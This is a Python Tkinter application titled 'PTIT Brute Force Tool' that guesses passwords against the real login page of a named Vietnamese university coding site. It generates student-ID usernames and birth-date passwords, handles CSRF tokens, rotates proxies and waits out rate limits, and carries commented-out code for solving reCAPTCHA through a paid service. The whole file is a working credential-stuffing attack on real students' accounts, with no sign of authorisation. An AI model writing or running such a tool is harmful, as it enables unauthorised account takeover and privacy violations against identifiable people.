import tkinter as tk
from tkinter import filedialog, messagebox
from threading import Thread
from io import BytesIO
from lxml import etree
from queue import Queue
import requests
import time
import random
from ass import get_words, generate_usernames, generate_passwords
#from proxies import get_working_proxy

import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

TARGET = 'https://code.ptit.edu.vn/login'
FIELD_KEYWORDS = {
    'username': ['username', 'user', 'login', 'email', 'log', 'uname', 'userid'],
    'password': ['password', 'pwd', 'pass', 'passwd', 'secret']
}

CONFIG = {
    'timeout': 10,
    'delay': 1,
    'success_indicators': {
        'status_codes': [200],
        'content': ['bài tập', 'tổng chữ số', 'pagination'],
        'url': ['/student/question']
    },
    'failure_indicators': {
        'status_codes': [403, 419, 429],
        'content': ['tài khoản hoặc mật khẩu không hợp lệ', 'đăng nhập không thành công'],
        'url': ['/login']
    }
}

PROXIES = [
    "156.38.112.11:80",
    "170.106.151.90:13001",
    "72.10.160.90:11121"
]

# TWO_CAPTCHA_API_KEY = "YOUR_2CAPTCHA_API_KEY"


def detect_fields(content):
    parser = etree.HTMLParser()
    tree = etree.parse(BytesIO(content), parser)
    params = {}
    username_field = None
    password_field = None
    csrf_token = None
    # recaptcha_sitekey = None
    
    # # Tìm sitekey của reCAPTCHA
    # for div in tree.findall('.//div'):
    #     if 'g-recaptcha' in div.get('class', ''):
    #         recaptcha_sitekey = div.get('data-sitekey')
    #         break
    # if not recaptcha_sitekey:
    #     for script in tree.findall('.//script'):
    #         src = script.get('src', '')
    #         if 'recaptcha' in src and 'sitekey' in src:
    #             # Giả sử sitekey nằm trong src, phân tích nếu cần
    #             import re
    #             match = re.search(r'sitekey=([^&]+)', src)
    #             if match:
    #                 recaptcha_sitekey = match.group(1)
    #                 break
    
 
    for meta in tree.findall('.//meta'):
        if meta.get('name') == 'csrf-token':
            csrf_token = meta.get('content')
            break
    if not csrf_token:
        for input_elem in tree.findall('.//input'):
            if input_elem.get('name') == '_token':
                csrf_token = input_elem.get('value')
                break

    
    
    for elem in tree.findall('//input'):
        name = elem.get('name')
        if not name:
            continue
        params[name] = elem.get('value', '')

        name_lower = name.lower()
        for keyword in FIELD_KEYWORDS['username']:
            if keyword in name_lower and not username_field:
                username_field = name
                break
        for keyword in FIELD_KEYWORDS['password']:
            if keyword in name_lower and not password_field:
                password_field = name
                break
        if elem.get('type') == 'password' and not password_field:
            password_field = name

    if csrf_token:
        params['_token'] = csrf_token
    return params, username_field, password_field #recaptcha_sitekey


class Bruter:
    def __init__(self, url):
        self.url = url
        self.found = False
        self.headers = {
            'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.7.0',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
            'Referer': self.url,
        }

    def reset_session(self, log_callback):
        session = requests.Session()
        proxy = random.choice(PROXIES)
        log_callback(f"Using proxy: {proxy}")
        session.get('https://code.ptit.edu.vn/logout', headers=self.headers, verify=False)
        return session
    
    # def reset_session(self, log_callback):
    #     session = requests.Session()
    #     # Dùng proxy thực sự
    #     proxy = get_working_proxy(log_callback=log_callback)
    #     if proxy:
    #         session.proxies.update(proxy)
    #         log_callback(f"Using proxy: {proxy['http']}")
    #     else:
    #         log_callback("No working proxy found, running without proxy")
        
    #     session.get('https://code.ptit.edu.vn/logout', headers=self.headers, verify=False)
    #     return session
    
    # def solve_recaptcha(sitekey, url, api_key, log_callback):
    #     try:
    #     # Gửi yêu cầu đến 2Captcha
    #         log_callback("Sending reCAPTCHA to 2Captcha...")
    #         captcha_id = requests.post(
    #         "http://2captcha.com/in.php",
    #         data={
    #             "key": api_key,
    #             "method": "userrecaptcha",
    #             "googlekey": sitekey,
    #             "pageurl": url,
    #             "json": 1
    #         }
    #     ).json()

    #         if captcha_id.get("status") != 1:
    #             log_callback(f"2Captcha error: {captcha_id.get('error_text')}")
    #             return None

    #         captcha_id = captcha_id["request"]
    #         log_callback(f"Received captcha ID: {captcha_id}")

    #     # Chờ lấy token
    #         for _ in range(20):  # Chờ tối đa ~120 giây
    #             time.sleep(6)
    #             result = requests.get(
    #                 f"http://2captcha.com/res.php?key={api_key}&action=get&id={captcha_id}&json=1"
    #                 ).json()
    #             if result.get("status") == 1:
    #                 log_callback("reCAPTCHA solved!")
    #                 return result["request"]
    #             elif "CAPCHA_NOT_READY" not in result.get("request", ""):
    #                 log_callback(f"2Captcha error: {result.get('request')}")
    #                 return None
    #         log_callback("Timeout waiting for reCAPTCHA solution")
    #         return None
    #     except Exception as e:
    #         log_callback(f"Error solving reCAPTCHA: {e}")
    #         return None
    def is_success(self, response):
        content_lower = response.text.lower()
        final_url = response.url.lower()

        
        print(f"Debug - Status: {response.status_code}, URL: {final_url}")
        print(f"Debug - Content sample: {response.text[:500]}")

        for fail_keyword in CONFIG['failure_indicators']['content']:
            if fail_keyword in content_lower:
                return False
        if any(fail_url in final_url for fail_url in CONFIG['failure_indicators']['url']):
            return False

        
        if response.status_code in CONFIG['success_indicators']['status_codes']:
            if any(success_url in final_url for success_url in CONFIG['success_indicators']['url']):
                return True
            for success_keyword in CONFIG['success_indicators']['content']:
                if success_keyword in content_lower:
                    return True
        return False

    def brute_force(self, usernames, passwords, log_callback):
        while not usernames.empty() and not self.found:
            username = usernames.get()
            session = self.reset_session(log_callback)
            try:
                resp0 = session.get(self.url, headers=self.headers, verify=False)
                params, username_field, password_field = detect_fields(resp0.content)

                if not username_field or not password_field or '_token' not in params:
                    log_callback("Error: Could not detect username, password fields, or CSRF token!")
                    return

                params[username_field] = username
                log_callback(f"Detected - Username: {username_field}, Password: {password_field}")
                # # Xử lý reCAPTCHA 
                # if recaptcha_sitekey:
                #     log_callback(f"reCAPTCHA detected with sitekey: {recaptcha_sitekey}")
                #     recaptcha_token = solve_recaptcha(recaptcha_sitekey, self.url, TWO_CAPTCHA_API_KEY, log_callback)
                # if not recaptcha_token:
                #     log_callback("Failed to solve reCAPTCHA. Skipping this attempt.")
                #     continue
                # params['g-recaptcha-response'] = recaptcha_token
                # log_callback(f"Using reCAPTCHA token: {recaptcha_token[:20]}...")
                
                password_queue = Queue()
                for passwd in list(passwords.queue):
                    password_queue.put(passwd)

                while not password_queue.empty() and not self.found:
                    passwd = password_queue.get()
                    log_callback(f"Trying: {username} / {passwd}")
                    params[password_field] = passwd

                    try:
                        resp1 = session.post(self.url, data=params, headers=self.headers, 
                                           timeout=CONFIG['timeout'], allow_redirects=True, verify=False)
                        log_callback(f"Status: {resp1.status_code}, Final URL: {resp1.url}")
                        if self.is_success(resp1):
                            self.found = True
                            log_callback(f"Success! Username: {username}, Password: {passwd}")
                            return
                        elif resp1.status_code in CONFIG['failure_indicators']['status_codes']:
                            if resp1.status_code == 403:
                                log_callback("Blocked by WAF")
                                break
                            elif resp1.status_code == 429:
                                log_callback("Rate-limited. Sleeping for 30 seconds...")
                                time.sleep(30)
                        time.sleep(CONFIG['delay'])
                    except requests.RequestException as e:
                        log_callback(f"Error: {e}. Retrying after 5 seconds...")
                        time.sleep(5)
            except requests.RequestException as e:
                log_callback(f"Connection error: {e}")

# GUI
class BruteForceApp:
    def __init__(self, master):
        self.master = master
        self.master.title("PTIT Brute Force Tool")
        self.master.geometry("600x600")
        self.passwords = None
        self.usernames = None
        self.running = False
        self.use_generated_passwords = False
        self.create_initial_window()

    def create_initial_window(self):
        self.initial_frame = tk.Frame(self.master)
        self.initial_frame.pack(pady=20)

        tk.Label(self.initial_frame, text="Nhập thông tin để sinh username:").pack()
        tk.Label(self.initial_frame, text="Mã cơ sở (ví dụ: B22DCAT):").pack()
        self.base_entry = tk.Entry(self.initial_frame, width=30)
        self.base_entry.pack()

        tk.Label(self.initial_frame, text="Số bắt đầu (ví dụ: 065):").pack()
        self.start_entry = tk.Entry(self.initial_frame, width=10)
        self.start_entry.pack()

        tk.Label(self.initial_frame, text="Số kết thúc (ví dụ: 070):").pack()
        self.end_entry = tk.Entry(self.initial_frame, width=10)
        self.end_entry.pack()

        tk.Button(self.initial_frame, text="Sinh username và tiếp tục", 
                 command=self.generate_and_proceed).pack(pady=10)

    def generate_and_proceed(self):
        base = self.base_entry.get().strip()
        start = self.start_entry.get().strip()
        end = self.end_entry.get().strip()

        if not base or not start or not end:
            messagebox.showwarning("Thiếu thông tin", "Hãy nhập đầy đủ mã cơ sở, số bắt đầu và kết thúc")
            return

        try:
           
            start_num = int(start.lstrip('0') or '0')
            end_num = int(end.lstrip('0') or '0')
            if start_num >= end_num:
                raise ValueError("Số bắt đầu phải nhỏ hơn số kết thúc")
            
            username_file = generate_usernames(base, start, end)
            messagebox.showinfo("Thành công", f"Đã sinh username và lưu vào {username_file}")
            self.initial_frame.destroy()
            self.create_main_window()
        except ValueError as e:
            messagebox.showerror("Lỗi", f"Đầu vào không hợp lệ: {e}")

    def create_main_window(self):
        tk.Label(self.master, text="URL (mặc định: https://code.ptit.edu.vn/login):").pack()
        self.url_entry = tk.Entry(self.master, width=60)
        self.url_entry.insert(0, "https://code.ptit.edu.vn/login")
        self.url_entry.pack()

        tk.Label(self.master, text="Chọn file username:").pack()
        tk.Button(self.master, text="Chọn file", command=self.load_usernames).pack()
        self.username_label = tk.Label(self.master, text="Chưa chọn file", fg="gray")
        self.username_label.pack()

        tk.Label(self.master, text="Chọn cách nhập mật khẩu:").pack()
        self.password_option = tk.StringVar(value="file")
        tk.Radiobutton(self.master, text="Sử dụng file mật khẩu", 
                      variable=self.password_option, value="file", 
                      command=self.toggle_password_input).pack()
        tk.Radiobutton(self.master, text="Tự tạo mật khẩu (DDMMYYYY)", 
                       variable=self.password_option, value="generate", 
                       command=self.toggle_password_input).pack()

       
        self.password_file_frame = tk.Frame(self.master)
        tk.Button(self.password_file_frame, text="Chọn file", command=self.load_passwords).pack()
        self.password_label = tk.Label(self.password_file_frame, text="Chưa chọn file", fg="gray")
        self.password_label.pack()

        
        self.generate_password_button = tk.Button(self.master, text="Sinh mật khẩu", 
                                                command=self.open_password_window)
        
        self.start_button = tk.Button(self.master, text="Bắt đầu brute force", 
                                     command=self.start_attack)
        self.start_button.pack(pady=10)
        tk.Button(self.master, text="Dừng", command=self.stop_attack).pack(pady=5)

        self.result_label = tk.Label(self.master, text="")
        self.result_label.pack(pady=5)

        self.log_text = tk.Text(self.master, height=15)
        self.log_text.pack()

        
        self.toggle_password_input()

    def open_password_window(self):
        
        password_window = tk.Toplevel(self.master)
        password_window.title("Sinh mật khẩu")
        password_window.geometry("400x300")

        frame = tk.Frame(password_window)
        frame.pack(pady=20)

        tk.Label(frame, text="Nhập thông tin để sinh mật khẩu:").pack()
        tk.Label(frame, text="Năm bắt đầu (ví dụ: 2000):").pack()
        start_year_entry = tk.Entry(frame, width=10)
        start_year_entry.pack()

        tk.Label(frame, text="Năm kết thúc (ví dụ: 2004):").pack()
        end_year_entry = tk.Entry(frame, width=10)
        end_year_entry.pack()

        def generate_passwords_and_close():
            start_year = start_year_entry.get().strip()
            end_year = end_year_entry.get().strip()

            if not start_year or not end_year:
                messagebox.showwarning("Thiếu thông tin", 
                                      "Hãy nhập năm bắt đầu và kết thúc")
                return

            try:
                start_year, end_year = int(start_year), int(end_year)
                if start_year > end_year:
                    raise ValueError("Năm bắt đầu không lớn hơn năm kết thúc")
                password_file = generate_passwords(start_year, end_year)
                messagebox.showinfo("Thành công", 
                                   f"Đã sinh mật khẩu và lưu vào {password_file}")
                self.passwords = get_words(password_file)
                self.password_label.config(text=f"Đã tạo: {password_file}", fg="green")
                password_window.destroy()
            except ValueError as e:
                messagebox.showerror("Lỗi", f"Đầu vào không hợp lệ: {e}")

        tk.Button(frame, text="Sinh mật khẩu và tiếp tục", 
                 command=generate_passwords_and_close).pack(pady=10)

    def toggle_password_input(self):
        if self.password_option.get() == "file":
            self.password_file_frame.pack(before=self.start_button)
            self.generate_password_button.pack_forget()
            self.use_generated_passwords = False
        else:
            self.password_file_frame.pack_forget()
            self.generate_password_button.pack(before=self.start_button)
            self.use_generated_passwords = True

    def load_usernames(self):
        path = filedialog.askopenfilename(filetypes=[("Text files", "*.txt")])
        if path:
            self.usernames = get_words(path)
            self.username_label.config(text=path, fg="green")

    def load_passwords(self):
        path = filedialog.askopenfilename(filetypes=[("Text files", "*.txt")])
        if path:
            self.passwords = get_words(path)
            self.password_label.config(text=path, fg="green")

    def start_attack(self):
        url = self.url_entry.get().strip()

        if not url:
            messagebox.showwarning("Thiếu thông tin", "Hãy nhập URL")
            return
        if not self.usernames:
            messagebox.showwarning("Thiếu file", "Hãy chọn file username")
            return
        if not self.passwords:
            messagebox.showwarning("Thiếu file", "Hãy chọn file mật khẩu")
            return

        self.running = True
        self.result_label.config(text="Đang thử...", fg="blue")
        self.log_text.delete(1.0, tk.END)

        bruter = Bruter(url)
        self.bruter = bruter
        thread = Thread(target=bruter.brute_force, args=(self.usernames, self.passwords, self.update_log))
        thread.daemon = True
        thread.start()

    def stop_attack(self):
        self.running = False
        if hasattr(self, 'bruter'):
            self.bruter.found = True
        self.result_label.config(text="Đã dừng", fg="orange")

    def update_log(self, message):
        self.log_text.insert(tk.END, message + "\n")
        self.log_text.see(tk.END)
        if "Success" in message:
            self.result_label.config(text=message, fg="green")
            self.running = False
            if hasattr(self, 'bruter'):
                self.bruter.found = True
        elif "Error" in message or "Blocked" in message:
            self.result_label.config(text=message, fg="red")



if __name__ == "__main__":
    root = tk.Tk()
    app = BruteForceApp(root)
    root.mainloop()